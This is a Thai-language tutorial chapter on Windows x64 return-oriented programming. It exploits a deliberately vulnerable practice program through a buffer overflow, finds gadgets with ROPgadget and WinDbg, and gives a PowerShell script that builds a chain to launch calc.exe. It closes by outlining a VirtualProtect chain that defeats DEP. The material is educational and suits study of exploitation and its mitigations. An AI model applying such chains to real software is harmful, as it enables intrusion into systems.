---
title: ROP (Return Oriented Programming)
order: 30
draft: false
description: ต่อ gadget เหมือนเดิม แต่คราวนี้ต้องเล่นตามกติกาของ Windows
cover: /images/pwnbook/windows/stack-based/rop/cover.png
downloads:
  - name: win-rop.zip
    url: /downloads/pwnbook/windows/win-rop.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
date: 2026-12-23
---

# บทนำ

บทที่แล้วเราเขียน shellcode กันมาอย่างดีเลยครับ แต่สุดท้ายก็เอาไปวางบน Stack แล้วรันไม่ได้ เพราะ `DEP` เปิดอยู่เสมอบน Windows x64

> [!TIP] 💡 แนวคิด
> ในเมื่อเราเอาโค้ดของตัวเองเข้าไปรันไม่ได้ เราก็ **ยืมโค้ดที่มีอยู่แล้วในโปรแกรม** มาใช้แทนสิครับ \
> ซึ่งก็คือ `ROP` หรือ `Return Oriented Programming` นั่นเอง

idea ของ `ROP` เหมือนกับฝั่ง Linux ทุกอย่างเลยครับ ถ้าใครยังไม่เคยอ่าน แนะนำให้ไปอ่าน [ROP (Return Oriented Programming)](/pwnbook/userland/stack-based/rop/) ก่อนนะครับ ^^

บทนี้ผมจะเน้นไปที่ **สิ่งที่เปลี่ยนไป** เมื่อมาทำบน Windows

|  | Linux | Windows |
|:---|:---|:---|
| Argument ตัวแรก | `rdi` → หา `pop rdi; ret` | `rcx` → หา **`pop rcx; ret`** |
| Argument ตัวที่สอง | `rsi` | `rdx` |
| Argument ตัวที่ 3, 4 | `rdx`, `rcx` | `r8`, `r9` |
| ที่ว่างบน Stack | - | ต้องเผื่อ `Shadow Space` 0x20 bytes |
| เป้าหมายยอดฮิต | `system("/bin/sh")` | `WinExec("calc.exe", 1)` |

----
# โจทย์

```c {6,8-11,16}
// rop.c
#define _CRT_SECURE_NO_WARNINGS
#include <stdio.h>
#include <windows.h>

char *hint = "calc.exe";

void run(char *cmd) {
    WinExec(cmd, SW_SHOW);
    ExitProcess(0);
}

void vuln() {
    char buff[32];
    printf("name? ");
    scanf("%s", buff);
    printf("hello %s\n", buff);
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (0) run(hint);
    vuln();
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi rop.c /Fe:rop.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

ช่องโหว่ก็ยังเป็น `Buffer Overflow` ตัวเดิม offset `40` bytes เหมือนบทที่แล้วเลยครับ แต่คราวนี้ **ไม่มี `win()` ให้กระโดดไปแล้ว**

สิ่งที่เรามีคือ

- ฟังก์ชัน `run(cmd)` ที่จะรันคำสั่งอะไรก็ได้ที่ส่งเข้าไป
- string `"calc.exe"` ที่นอนอยู่ในโปรแกรม

ถ้านึกถึงฝั่ง Linux มันก็คือโจทย์ที่มี `system()` กับ `"/bin/sh"` ให้ แต่ไม่มีใครเรียกให้เรานั่นแหละครับ

> [!IMPORTANT] เป้าหมาย
> เรียก `run("calc.exe")` ให้ได้ \
> หมายความว่าก่อนจะกระโดดไปที่ `run` เราต้องทำให้ **`rcx` ชี้ไปที่ `"calc.exe"`** ก่อน

# หา Gadget

ข่าวดีคือเครื่องมือที่เราใช้กันอยู่บน Linux อย่าง [ROPgadget](https://github.com/JonathanSalwan/ROPgadget) อ่านไฟล์ `PE` ได้ด้วยครับ เพราะฉะนั้นแล้วก็เอา `rop.exe` ไปหา gadget บน Linux ได้เลย

```bash
$ ROPgadget --binary rop.exe | tail -1
Unique gadgets found: 37594
```

3 หมื่นกว่าตัวเลยครับ เยอะขนาดนี้เพราะ `MSVC` ยัด C Runtime เข้ามาในตัว `.exe` ด้วย (`/MT`) อย่างที่เราคุยกันไปในบทแรก

ทีนี้ก็หา `pop rcx ; ret` กัน

```bash
$ ROPgadget --binary rop.exe | grep ": pop rcx ; ret"
$
```

> อ้าว ไม่มี 😭

ไม่มีจริง ๆ ครับ gadget สวย ๆ แบบ `pop rcx ; ret` เนี่ย บน Windows หายากกว่า `pop rdi ; ret` ของฝั่ง Linux พอสมควร

แต่ไม่ต้องตกใจไปครับ gadget ไม่จำเป็นต้อง "สะอาด" ขนาดนั้นก็ได้ ขอแค่ของที่แถมมาตรงกลางไม่ทำให้อะไรพังก็พอ

```bash
$ ROPgadget --binary rop.exe | grep ": pop rcx ;" | grep "ret$"
...
0x00000001400708ac : pop rcx ; clc ; ret
0x0000000140070886 : pop rcx ; cld ; ret
...
```

`pop rcx ; clc ; ret` ใช้ได้เลยครับ `clc` แค่ไป clear `Carry Flag` ซึ่งไม่ได้ส่งผลอะไรกับเราเลย

> [!NOTE]
> อีกตัวที่นิยมใช้กันบน Windows คือ [rp++](https://github.com/0vercl0k/rp) ครับ เร็วมาก และ รันบน Windows ได้เลย

# หา Address ที่เหลือ

ส่วน address ของ `run` กับ string `"calc.exe"` ก็ถามจาก `WinDbg` ได้เลยครับ

```text title="WinDbg"
0:000> x rop!run
00000001`40001000 rop!run (char *)
0:000> x rop!hint
00000001`40086000 rop!hint = 0x00000001`40086008 "calc.exe"
```

> [!WARNING]
> ระวังนิดนึงนะครับ `hint` ที่ `0x140086000` เป็นแค่ **ตัวแปรที่เก็บ pointer** ส่วนตัว string จริง ๆ อยู่ที่ `0x140086008` \
> สิ่งที่ต้องใส่ใน `rcx` คือ address ของ string ครับ ไม่ใช่ address ของตัวแปร

# ROP Chain

ได้ของครบแล้วก็เอามาต่อกันครับ

```stack title="ROP Chain"
buff | "A" x 40
! +0x28 | 0x1400708ac | `pop rcx ; clc ; ret` ทับ Return Address
+0x30 | 0x140086008 | `"calc.exe"` ถูก pop เข้า `rcx`
+0x38 | 0x140001026 | `ret` จัด Stack Alignment
* +0x40 | 0x140001000 | `run()`
```

```powershell title="exploit.ps1"
function p64([UInt64]$v) { [BitConverter]::GetBytes($v) }

$pop_rcx = 0x1400708ac   # pop rcx ; clc ; ret
$ret     = 0x140001026   # ret
$calc    = 0x140086008   # "calc.exe"
$run     = 0x140001000   # run()

$payload  = [byte[]](,0x41 * 40)
$payload += p64 $pop_rcx
$payload += p64 $calc
$payload += p64 $ret
$payload += p64 $run
$payload += 0x0a

[IO.File]::WriteAllBytes("C:\pwn\rop.bin", $payload)
```

> [!TIP]
> `PowerShell` ไม่มี `p64()` ให้ใช้เหมือน `pwntools` ครับ ผมเลยเขียนขึ้นมาเองบรรทัดนึง `[BitConverter]::GetBytes()` จะแปลงตัวเลขเป็น 8 bytes แบบ little endian ให้เลย

ก่อนจะรัน เรามาดูกันก่อนครับว่า chain ของเราไปนอนอยู่บน Stack ถูกต้องไหม ผมวาง breakpoint ไว้ที่ `ret` ของ `vuln` เหมือนเดิม

![stack](/images/pwnbook/windows/stack-based/rop/rop-stack.png "ROP Chain บน Stack ตอนที่กำลังจะ `ret`")

สวยงามครับ เรามาไล่ดูกันทีละขั้นว่าจะเกิดอะไรขึ้นต่อจากนี้

- [1] `ret` ของ `vuln` หยิบ `0x1400708ac` ไปใส่ `rip` → ไปรัน `pop rcx`
- [2] `pop rcx` หยิบ `0x140086008` (`"calc.exe"`) ใส่ `rcx` → `clc` → `ret`
- [3] `ret` หยิบ `0x140001026` ซึ่งเป็น `ret` เปล่า ๆ อีกตัว → `ret`
- [4] `ret` หยิบ `0x140001000` → เข้าไปที่ `run` พร้อมกับ `rcx = "calc.exe"`

> [!NOTE] `ret` ตรงกลางมีไว้ทำไม ?
> `Stack Alignment` เจ้าเก่าครับ ผมลองเอาออกแล้วโปรแกรมพังด้วย `0xC0000005` ใน `WinExec` เลย \
> ถ้า chain ของเราถูกต้องทุกอย่างแต่ดันพังข้างใน API ของ Windows ให้ลองเพิ่ม หรือ ลด `ret` ดูสักตัวนึงก่อนเสมอครับ

![calc](/images/pwnbook/windows/stack-based/rop/rop-calc.png "calc เด้งแล้ววว")

`calc.exe` เด้งขึ้นมาแล้วครับ ทั้ง ๆ ที่เราไม่ได้เอาโค้ดของตัวเองเข้าไปรันเลยสักบรรทัดเดียว ^^

> [!CAUTION] ระวัง Bad Characters
> โจทย์นี้รับ input ด้วย `scanf("%s")` ซึ่งจะหยุดอ่านเมื่อเจอ whitespace (`0x09` - `0x0d` และ `0x20`) \
> เพราะฉะนั้นแล้วถ้า gadget ที่เราเลือกมี byte พวกนี้อยู่ใน address chain ก็จะขาดกลางทางครับ เวลาเลือก gadget ให้เช็คตรงนี้ด้วยเสมอ

# แล้ว Shellcode ล่ะ ?

จำได้ไหมครับว่าบทที่แล้วเราค้างกันไว้ที่ไหน ?

เรามี shellcode แต่รันบน Stack ไม่ได้เพราะ `DEP` ทีนี้เรามี `ROP` แล้ว เพราะฉะนั้น idea ก็คือ

1. `ROP` ไปเรียก **`VirtualProtect`** เพื่อเปลี่ยน Permission ของ Stack ให้เป็น `RWX`
2. แล้วค่อยกระโดดไปหา shellcode ที่วางไว้บน Stack

```c
BOOL VirtualProtect(
    LPVOID lpAddress,       // rcx = address ของ shellcode
    SIZE_T dwSize,          // rdx = ขนาด
    DWORD  flNewProtect,    // r8  = 0x40 (PAGE_EXECUTE_READWRITE)
    PDWORD lpflOldProtect   // r9  = address ที่เขียนได้
);
```

> "ก็แค่หา gadget เพิ่มอีก 3 ตัวไม่ใช่หรอ ?"

ปัญหาคือ มันต้องใช้ argument ถึง 4 ตัวครับ และ ถ้าลองหาใน `rop.exe` ดู

```bash
$ ROPgadget --binary rop.exe | grep -E ": pop (rdx|r8|r9) ; ret$"
$
```

ไม่มีเลยสักตัว 😭 gadget ที่คุม `r8` กับ `r9` ได้เนี่ยหายากมาก ๆ ครับ

เพราะฉะนั้นแล้วในโลกจริง เรามักจะต้องไปยืม gadget จาก `DLL` ตัวใหญ่ ๆ อย่าง `ntdll.dll` หรือ `kernel32.dll` แทน ซึ่งนั่นก็หมายความว่าเราต้อง **รู้ address ของ `DLL` ที่โดน `ASLR` สุ่มไว้ให้ได้ก่อน**

เห็นไหมครับว่า mitigation แต่ละตัวมันเกี่ยวกันไปหมดเลย 555

ไฟล์ทั้งหมดอยู่ใน `win-rop.zip` ด้านบนนะครับ

ประมาณนี้ครับ! บทถัดไปเราจะมาเรียก `VirtualProtect` กันจริง ๆ ครับ ^^
